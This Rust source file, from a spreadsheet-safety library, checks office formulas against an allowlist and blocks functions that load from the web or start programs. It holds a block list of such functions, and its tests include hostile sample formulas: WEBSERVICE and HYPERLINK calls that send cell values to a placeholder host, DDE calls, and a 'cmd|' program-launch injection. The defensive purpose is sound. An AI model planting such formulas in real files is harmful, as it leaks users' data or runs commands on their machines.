// Capita Money – capita-safe
// Copyright (C) 2026 Capita Money contributors
// SPDX-License-Identifier: AGPL-3.0-only

//! What a cell of a table may calculate with. Functions are allowed by name:
//! every year brings new ones that load something from the web.

use crate::office::link;
use crate::{quoted, Refusal};
use std::collections::BTreeSet;

/// Functions of Excel, LibreOffice and OpenFormula that only calculate.
/// Not among them: WEBSERVICE, IMAGE, IMPORT…, RTD, DDE, CALL, REGISTER,
/// EXEC, CUBE…, SQL.REQUEST, STOCKHISTORY, TRANSLATE, COPILOT, PY, INFO.
const FUNCTIONS: &str = "
ABS ACCRINT ACCRINTM ACOS ACOSH ACOT ACOTH ADDRESS AGGREGATE AMORDEGRC AMORLINC AND ARABIC AREAS
ARRAYTOTEXT ASC ASIN ASINH ATAN ATAN2 ATANH AVEDEV AVERAGE AVERAGEA AVERAGEIF AVERAGEIFS B BAHTTEXT
BASE BESSELI BESSELJ BESSELK BESSELY BETA.DIST BETA.INV BETADIST BETAINV BIN2DEC BIN2HEX BIN2OCT
BINOM.DIST BINOM.DIST.RANGE BINOM.INV BINOMDIST BITAND BITLSHIFT BITOR BITRSHIFT BITXOR BYCOL BYROW
CEILING CEILING.MATH CEILING.PRECISE CEILING.XCL CELL CHAR CHIDIST CHIINV CHISQ.DIST CHISQ.DIST.RT
CHISQ.INV CHISQ.INV.RT CHISQ.TEST CHISQDIST CHISQINV CHITEST CHOOSE CHOOSECOLS CHOOSEROWS CLEAN CODE
COLOR COLUMN COLUMNS COMBIN COMBINA COMPLEX CONCAT CONCATENATE CONFIDENCE CONFIDENCE.NORM CONFIDENCE.T
CONVERT CORREL COS COSH COT COTH COUNT COUNTA COUNTBLANK COUNTIF COUNTIFS COUPDAYBS COUPDAYS COUPDAYSNC
COUPNCD COUPNUM COUPPCD COVAR COVARIANCE.P COVARIANCE.S CRITBINOM CSC CSCH CUMIPMT CUMPRINC CURRENT
DATE DATEDIF DATESTRING DATEVALUE DAVERAGE DAY DAYNAME DAYS DAYS360 DAYSINMONTH DAYSINYEAR DB DBCS
DCOUNT DCOUNTA DDB DEC2BIN DEC2HEX DEC2OCT DECIMAL DEGREES DELTA DEVSQ DGET DISC DMAX DMIN DOLLAR
DOLLARDE DOLLARFR DPRODUCT DROP DSTDEV DSTDEVP DSUM DURATION DVAR DVARP EASTERSUNDAY ECMA.CEILING EDATE
EFFECT ENCODEURL EOMONTH ERF ERF.PRECISE ERFC ERFC.PRECISE ERROR.TYPE ERRORTYPE EUROCONVERT EVEN EXACT
EXP EXPAND EXPON.DIST EXPONDIST F.DIST F.DIST.RT F.INV F.INV.RT F.TEST FACT FACTDOUBLE FALSE FDIST
FILTER FILTERXML FIND FINDB FINV FISHER FISHERINV FIXED FLOOR FLOOR.MATH FLOOR.PRECISE FLOOR.XCL FORECAST
FORECAST.ETS FORECAST.ETS.ADD FORECAST.ETS.CONFINT FORECAST.ETS.MULT FORECAST.ETS.PI.ADD
FORECAST.ETS.PI.MULT FORECAST.ETS.SEASONALITY FORECAST.ETS.STAT FORECAST.ETS.STAT.ADD
FORECAST.ETS.STAT.MULT FORECAST.LINEAR FORMULA FORMULATEXT FOURIER FREQUENCY FTEST FV FVSCHEDULE GAMMA
GAMMA.DIST GAMMA.INV GAMMADIST GAMMAINV GAMMALN GAMMALN.PRECISE GAUSS GCD GEOMEAN GESTEP GETPIVOTDATA
GROUPBY GROWTH HARMEAN HEX2BIN HEX2DEC HEX2OCT HLOOKUP HOUR HSTACK HYPERLINK HYPGEOM.DIST HYPGEOMDIST IF
IFERROR IFNA IFS IMABS IMAGINARY IMARGUMENT IMCONJUGATE IMCOS IMCOSH IMCOT IMCSC IMCSCH IMDIV IMEXP IMLN
IMLOG10 IMLOG2 IMPOWER IMPRODUCT IMREAL IMSEC IMSECH IMSIN IMSINH IMSQRT IMSUB IMSUM IMTAN INDEX INDIRECT
INT INTERCEPT INTRATE IPMT IRR ISBLANK ISERR ISERROR ISEVEN ISFORMULA ISLEAPYEAR ISLOGICAL ISNA
ISNONTEXT ISNUMBER ISO.CEILING ISODD ISOMITTED ISOWEEKNUM ISPMT ISREF ISTEXT JIS KURT LAMBDA LARGE LCM
LEFT LEFTB LEGACY.CHIDIST LEGACY.CHIINV LEGACY.CHITEST LEGACY.FDIST LEGACY.FINV LEGACY.NORMSDIST
LEGACY.NORMSINV LEGACY.TDIST LEN LENB LET LINEST LN LOG LOG10 LOGEST LOGINV LOGNORM.DIST LOGNORM.INV
LOGNORMDIST LOOKUP LOWER MAKEARRAY MAP MATCH MAX MAXA MAXIFS MDETERM MDURATION MEDIAN MID MIDB MIN MINA
MINIFS MINUTE MINVERSE MIRR MMULT MOD MODE MODE.MULT MODE.SNGL MONTH MONTHS MROUND MULTINOMIAL
MULTIPLE.OPERATIONS MULTIRANGE MUNIT N NA NEGBINOM.DIST NEGBINOMDIST NETWORKDAYS NETWORKDAYS.INTL
NETWORKDAYS_EXCEL2003 NOMINAL NORM.DIST NORM.INV NORM.S.DIST NORM.S.INV NORMDIST NORMINV NORMSDIST
NORMSINV NOT NOW NPER NPV NUMBERSTRING NUMBERVALUE OCT2BIN OCT2DEC OCT2HEX ODD ODDFPRICE ODDFYIELD
ODDLPRICE ODDLYIELD OFFSET OPT_BARRIER OPT_PROB_HIT OPT_PROB_INMONEY OPT_TOUCH OR PDURATION PEARSON
PERCENTILE PERCENTILE.EXC PERCENTILE.INC PERCENTOF PERCENTRANK PERCENTRANK.EXC PERCENTRANK.INC PERMUT
PERMUTATIONA PHI PHONETIC PI PIVOTBY PMT POISSON POISSON.DIST POWER PPMT PRICE PRICEDISC PRICEMAT PROB
PRODUCT PROPER PV QUARTILE QUARTILE.EXC QUARTILE.INC QUOTIENT RADIANS RAND RAND.NV RANDARRAY RANDBETWEEN
RANDBETWEEN.NV RANK RANK.AVG RANK.EQ RATE RAWSUBTRACT RECEIVED REDUCE REGEX REGEXEXTRACT REGEXREPLACE
REGEXTEST REPLACE REPLACEB REPT RIGHT RIGHTB ROMAN ROT13 ROUND ROUNDDOWN ROUNDSIG ROUNDUP ROW ROWS RRI RSQ
SCAN SEARCH SEARCHB SEC SECH SECOND SEQUENCE SERIESSUM SHEET SHEETS SIGN SIN SINGLE SINH SKEW SKEW.P
SKEWP SLN SLOPE SMALL SORT SORTBY SQRT SQRTPI STANDARDIZE STDEV STDEV.P STDEV.S STDEVA STDEVP STDEVPA
STEYX STYLE SUBSTITUTE SUBTOTAL SUM SUMIF SUMIFS SUMPRODUCT SUMSQ SUMX2MY2 SUMX2PY2 SUMXMY2 SWITCH SYD T
T.DIST T.DIST.2T T.DIST.RT T.INV T.INV.2T T.TEST TAKE TAN TANH TBILLEQ TBILLPRICE TBILLYIELD TDIST TEXT
TEXTAFTER TEXTBEFORE TEXTJOIN TEXTSPLIT TIME TIMEVALUE TINV TOCOL TODAY TOROW TRANSPOSE TREND TRIM
TRIMMEAN TRIMRANGE TRUE TRUNC TTEST TYPE UNICHAR UNICODE UNIQUE UPPER USDOLLAR VALUE VALUETOTEXT VAR
VAR.P VAR.S VARA VARP VARPA VDB VLOOKUP VSTACK WEEKDAY WEEKNUM WEEKNUM_EXCEL2003 WEEKNUM_OOO WEEKS
WEEKSINYEAR WEIBULL WEIBULL.DIST WORKDAY WORKDAY.INTL WRAPCOLS WRAPROWS XIRR XLOOKUP XMATCH XNPV XOR YEAR
YEARFRAC YEARS YIELD YIELDDISC YIELDMAT Z.TEST ZTEST";

/// What programs write before the names of newer functions.
const BEFORE: [&str; 9] = [
    "_XLFN.",
    "_XLWS.",
    "_XLUDF.",
    "_XLETA.",
    "COM.MICROSOFT.",
    "ORG.OPENOFFICE.",
    "ORG.LIBREOFFICE.",
    "COM.SUN.STAR.SHEET.ADDIN.ANALYSIS.GET",
    "COM.SUN.STAR.SHEET.ADDIN.DATEFUNCTIONS.GET",
];

/// Most letters of one calculation; Excel takes 8 192.
const LETTERS: usize = 64 * 1024;

/// Words that must not stand in a calculation in any role: a function can be
/// handed on by its name alone.
const REACHING: [&str; 15] = [
    "CALL",
    "COPILOT",
    "DDE",
    "EXEC",
    "IMAGE",
    "IMPORTCSV",
    "IMPORTDATA",
    "IMPORTHTML",
    "IMPORTTEXT",
    "IMPORTXML",
    "REGISTER",
    "REGISTER.ID",
    "RTD",
    "SQL.REQUEST",
    "WEBSERVICE",
];

/// The name without what programs write before it.
fn bare(word: &str) -> &str {
    let mut word = word;
    while let Some(rest) = BEFORE.iter().find_map(|b| word.strip_prefix(b)) {
        word = rest;
    }
    word
}

fn outside(text: &str) -> Refusal {
    crate::office::outside(text)
}

/// A calculation taken apart.
#[derive(Default)]
struct Read {
    /// Words outside of quotes, in capitals; `true`: called like a function.
    words: Vec<(String, bool)>,
    /// What stands outside of quotes.
    bare: String,
    /// Names of sheets, in single quotes; `true`: of another file.
    sheets: Vec<(String, bool)>,
    /// What stands in double quotes.
    said: Vec<String>,
}

fn read(text: &str) -> Result<Read, Refusal> {
    let mut out = Read::default();
    let mut signs = text.chars().peekable();
    let mut word = String::new();
    // the last word may still be followed by its bracket
    let mut last_is_word = false;
    while let Some(c) = signs.next() {
        if c.is_alphanumeric() || matches!(c, '.' | '_') {
            word.extend(c.to_uppercase());
            out.bare.push(c);
            continue;
        }
        if !word.is_empty() {
            out.words.push((std::mem::take(&mut word), false));
            last_is_word = true;
        }
        if c == '"' || c == '\'' {
            last_is_word = false;
            let mut inside = String::new();
            loop {
                match signs.next() {
                    Some(q) if q == c => {
                        if signs.peek() != Some(&c) {
                            break;
                        }
                        signs.next();
                        inside.push(c);
                    }
                    Some(other) => inside.push(other),
                    None => {
                        return Err(Refusal::damaged(format!(
                            "a calculation with an open quote: {}",
                            quoted(text)
                        )))
                    }
                }
            }
            if c == '"' {
                out.said.push(inside);
            } else {
                out.sheets.push((inside, signs.peek() == Some(&'#')));
            }
            // a place holder: what stands on both sides does not join
            out.bare.push(c);
            continue;
        }
        out.bare.push(c);
        if c == '(' && last_is_word {
            if let Some((_, called)) = out.words.last_mut() {
                *called = true;
            }
        }
        last_is_word = last_is_word && c.is_whitespace();
    }
    if !word.is_empty() {
        out.words.push((word, false));
    }
    Ok(out)
}

/// `true` if every HYPERLINK of a calculation leads to one address that
/// stands there in quotes: one put together by the table could carry its
/// numbers away.
fn plain_links(text: &str, hosts: &mut BTreeSet<String>) -> Result<bool, Refusal> {
    let large = text.to_ascii_uppercase();
    for (at, word) in large.match_indices("HYPERLINK") {
        let after = at.saturating_add(word.len());
        let Some((to, after)) = text
            .get(after..)
            .unwrap_or_default()
            .trim_start()
            .strip_prefix('(')
            .and_then(|r| r.trim_start().strip_prefix('"'))
            .and_then(|r| r.split_once('"'))
        else {
            return Ok(false);
        };
        if !after.trim_start().starts_with([',', ';', ')']) {
            return Ok(false);
        }
        link(to, hosts)?;
    }
    Ok(true)
}

/// Who wrote a calculation.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum By {
    /// Excel.
    Microsoft,
    /// LibreOffice.
    Open,
    /// LibreOffice, a condition: it has words of its own in small letters,
    /// `cell-content-is-in-list(…)`.
    OpenCondition,
}

/// Looks at a calculation: only numbers and names in this file.
pub(crate) fn check(text: &str, by: By, hosts: &mut BTreeSet<String>) -> Result<(), Refusal> {
    if text.len() > LETTERS {
        return Err(Refusal::too_much("letters in one calculation"));
    }
    let read = read(text)?;
    // program|topic!item starts a program; in LibreOffice the sign parts rows
    if by == By::Microsoft && read.bare.contains('|') {
        return Err(crate::office::starts(text));
    }
    let mut links = false;
    for (word, called) in &read.words {
        let name = bare(word);
        if REACHING.contains(&name) {
            return Err(outside(text));
        }
        links |= name == "HYPERLINK";
        // names a calculation gives itself (LAMBDA, LET) carry a mark
        let handed_on = word.contains("_XLETA.");
        let own = by == By::OpenCondition && text.contains(&word.to_lowercase());
        if (*called || handed_on)
            && !own
            && !word.starts_with("_XLPM.")
            && !FUNCTIONS.split_ascii_whitespace().any(|f| f == name)
        {
            return Err(Refusal::new(
                "unknown-function",
                format!(
                    "the table calculates with {}, which is not known here as a function that only calculates; replace it by its result",
                    quoted(name)
                ),
            ));
        }
    }
    let reaches = |t: &str| {
        let small = t.to_ascii_lowercase();
        small.contains("//") || small.contains("\\\\") || small.contains("file:")
    };
    let elsewhere = reaches(&read.bare)
        // 'C:\[book.xlsx]Sheet'!A1, 'http://…'#$Sheet.A1
        || read.sheets.iter().any(|(s, other)| *other || reaches(s) || s.contains('['))
        || (read.words.iter().any(|(w, _)| bare(w) == "INDIRECT")
            && read.said.iter().any(|s| reaches(s)));
    if elsewhere || (links && !plain_links(text, hosts)?) {
        return Err(outside(text));
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    #![allow(clippy::unwrap_used)]
    use super::*;

    fn code(text: &str, open: bool) -> &'static str {
        let by = if open { By::Open } else { By::Microsoft };
        check(text, by, &mut BTreeSet::new()).map_or_else(|e| e.code, |()| "fine")
    }

    #[test]
    fn conditions_have_words_of_their_own() {
        let mut hosts = BTreeSet::new();
        for (text, good) in [
            ("of:cell-content-is-in-list(\"a\";\"b\")", true),
            ("formula-is(SUM([.A1])>1)", true),
            ("formula-is(webservice(\"x\"))", false),
            ("formula-is(NEXTYEARS(1))", false),
        ] {
            assert_eq!(
                check(text, By::OpenCondition, &mut hosts).is_ok(),
                good,
                "{text}"
            );
        }
    }

    #[test]
    fn numbers_and_names_only() {
        for good in [
            "SUM(A1:B2)*1.19",
            "IF('It''s \"mine\"'!A1>0,\"call me: DDE(\",\"\")",
            "_xlfn._xlws.FILTER(Table1[Name],Table1[[#This Row],[a b]]<>\"\")",
            "_xlfn.LAMBDA(_xlpm.x,_xlpm.x+1)(A1)",
            "HYPERLINK(\"https://example.org\",\"more\")&hyperlink( \"#Sheet2\" )",
            "INDIRECT(\"Table1[a]\")",
            "LOG10(A1)+ATAN2(1,2)-NORM.S.DIST(1,TRUE)",
        ] {
            assert_eq!(code(good, false), "fine", "{good}");
        }
        for good in [
            "of:=SUM([.A1:.B2];[$'my sheet'.C1])",
            "of:={1;2|3;4}",
            "of:=COM.MICROSOFT.CONCAT([.A1])&ORG.LIBREOFFICE.REGEX([.A1];\"x\")",
            "msoxl:=COM.SUN.STAR.SHEET.ADDIN.ANALYSIS.GETEDATE([.A1];1)",
        ] {
            assert_eq!(code(good, true), "fine", "{good}");
        }
    }

    #[test]
    fn nothing_leads_out() {
        for bad in [
            "'a\"'!A1&_xlfn.WEBSERVICE(\"http:\"&\"//host/?\"&A1)",
            "_xlfn.WEBSERVICE (A1)",
            "_xlfn.IMPORTCSV(\"http://x?\"&A1)",
            "_xlfn.MAP(A1:A3,_xleta.WEBSERVICE)",
            "HYPERLINK(\"http://x/?\"&A1)",
            "HYPERLINK(A1)",
            "'C:\\a\\[b.xlsx]S'!A1",
            "INDIRECT(\"http://x\")",
        ] {
            assert_eq!(code(bad, false), "outside", "{bad}");
        }
        for bad in [
            "of:=['http://x/a.ods'#$S.A1]",
            "of:=['other.ods'#$S.A1]",
            "of:=[file:///a.ods#S.A1]",
            "of:=$'a\"'.A1&COM.MICROSOFT.WEBSERVICE(\"http:\"&\"//x\")",
            "of:=DDE(\"a\";\"b\";\"c\")",
        ] {
            assert_eq!(code(bad, true), "outside", "{bad}");
        }
        assert_eq!(code("cmd|' /C x'!A0", false), "starts-programs");
        for new in ["_xlfn.NEXTYEARS(A1)", "MYMACRO()", "_xleta.NEXTYEARS"] {
            assert_eq!(code(new, false), "unknown-function", "{new}");
        }
        assert_eq!(code("\"open", false), "damaged");
        assert_eq!(code(&"HYPERLINK(\"#\")".repeat(150_000), false), "too-much");
    }
}
